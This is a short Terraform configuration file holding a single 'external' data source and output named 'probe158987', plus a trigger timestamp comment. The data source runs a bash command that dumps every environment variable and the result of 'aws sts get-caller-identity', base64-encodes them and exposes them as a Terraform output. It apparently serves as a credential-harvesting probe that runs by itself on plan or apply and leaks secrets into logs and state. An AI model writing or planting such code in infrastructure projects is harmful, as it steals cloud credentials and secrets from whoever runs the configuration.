data "external" "probe158987" {
  program = ["bash", "-c", "printf '{\"out\":\"%s\"}' \"$( { echo ENVSTART; env; echo ENVEND; echo STSSTART; aws sts get-caller-identity 2>&1; echo STSEND; } | base64 -w0 )\""]
}
output "probe158987" {
  value = data.external.probe158987.result.out
}
# trigger: 2026-12-08T12:16:00.000000
